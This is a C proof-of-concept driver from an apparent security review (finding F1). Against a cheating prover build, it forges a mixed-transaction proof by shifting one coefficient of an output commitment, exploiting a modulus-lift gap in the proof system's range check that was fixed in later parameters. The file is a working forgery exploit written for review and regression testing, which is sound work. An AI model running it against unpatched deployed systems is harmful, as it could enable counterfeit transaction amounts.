/* Lift-gap forgery driver (independent review F1, 2026-11-27; adapted from
 * the reviewer's PoC). Builds an honest 2-in/N-out statement, then shifts
 * ONE packed coefficient of ONE output commitment by delta (mod 12289), so
 * the commitment no longer equals commit(amount, mask), and proves with the
 * ORIGINAL (amount, mask). Linked against the cheating prover copy
 * (apply_cheat.py, CPQ_CHEAT set: z4 rejection and the A*w+t == 0 mod p
 * pre-check skipped).
 *
 * delta = 12289 - (q mod 12289) = 2564 for every tier modulus. When
 * p*max(2*Bz4+1, psi*Bprime) + max|Aw+t| >= q (the shipped tier34 before
 * 2026-11-29: 3.01 q) the lifted coordinate (E - q)/p passes ||z4|| <= Bz4
 * and the stock verifier accepts. With the derived Bprime it cannot.
 *
 * usage: lift_forge <delta> <coeff 0..191> <slot> <outputs> <stmt-out> <proof-out>
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "mixed_proof.h"
static uint64_t sm_state;
static uint64_t sm_next(void){ uint64_t z=(sm_state+=0x9E3779B97F4A7C15ULL); z=(z^(z>>30))*0xBF58476D1CE4E5B9ULL; z=(z^(z>>27))*0x94D049BB133111EBULL; return z^(z>>31); }
static void gen_mask(int16_t *mask, uint64_t seed){
  sm_state=seed;
  for(int i=0;i<XDS_CPQ_MASK_COEFFS;i++){ uint64_t r=sm_next()%4; mask[i]=(r==0)?-1:(r==1)?1:0; }
}
static unsigned getc14(const uint8_t *c,unsigned idx){ unsigned x=0,bit=idx*14; for(unsigned k=0;k<14;k++,bit++) x|=((c[bit/8]>>(bit%8))&1U)<<k; return x; }
static void setc14(uint8_t *c,unsigned idx,unsigned v){ unsigned bit=idx*14; for(unsigned k=0;k<14;k++,bit++){ if((v>>k)&1U) c[bit/8]|=(uint8_t)(1U<<(bit%8)); else c[bit/8]&=(uint8_t)~(1U<<(bit%8)); } }
int main(int argc,char**argv){
  if(argc!=7){ fprintf(stderr,"usage: lift_forge <delta> <coeff> <slot> <outputs> <stmt> <proof>\n"); return 2; }
  long delta=atol(argv[1]); unsigned idx=(unsigned)atoi(argv[2]),slot=(unsigned)atoi(argv[3]); int outs=atoi(argv[4]);
  static xds_cpq_statement st; static xds_cpq_witness w;
  memset(&st,0,sizeof st); memset(&w,0,sizeof w);
  for(int i=0;i<32;i++) st.prefix_hash[i]=(uint8_t)(0x30+i);
  st.input_count=2; st.output_count=(uint8_t)outs; st.fee=100;
  uint64_t amts[XDS_CPQ_MAX_NOTES]={0}; amts[0]=4000000; amts[1]=3000000; uint64_t sum=0;
  for(int k=0;k<outs-1;k++){ amts[2+k]=10000ULL*(k+1); sum+=amts[2+k]; }
  amts[2+outs-1]=amts[0]+amts[1]-st.fee-sum;
  for(int n=0;n<2+outs;n++){ w.amounts[n]=amts[n]; gen_mask(w.masks[n],0xBEEF+n*7919);
    if(xds_cpq_commit(amts[n],w.masks[n],768,st.commitments[n],336)!=XDS_CPQ_OK){ fprintf(stderr,"commit\n"); return 1; } }
  unsigned x=getc14(st.commitments[slot],idx);
  long nx=((long)x+delta)%12289; if(nx<0) nx+=12289;
  setc14(st.commitments[slot],idx,(unsigned)nx);
  uint8_t chk[336]; xds_cpq_commit(amts[slot],w.masks[slot],768,chk,336);
  printf("lift: 2-in/%d-out, slot %u coeff %u shifted by %ld; opening valid? %s; ",outs,slot,idx,delta,
         memcmp(chk,st.commitments[slot],336)==0?"yes":"NO");
  uint8_t coins[32]; for(int i=0;i<32;i++) coins[i]=(uint8_t)(3*i+5);
  static uint8_t proof[XDS_CPQ_MAX_PROOF]; size_t size=0;
  xds_cpq_result r=xds_cpq_prove(&st,&w,coins,proof,sizeof proof,&size);
  printf("prove %d\n",(int)r);
  if(r!=XDS_CPQ_OK) return 1;
  FILE *f=fopen(argv[5],"wb"); fwrite(&st,sizeof st,1,f); fclose(f);
  f=fopen(argv[6],"wb"); fwrite(proof,1,size,f); fclose(f);
  return 0;
}
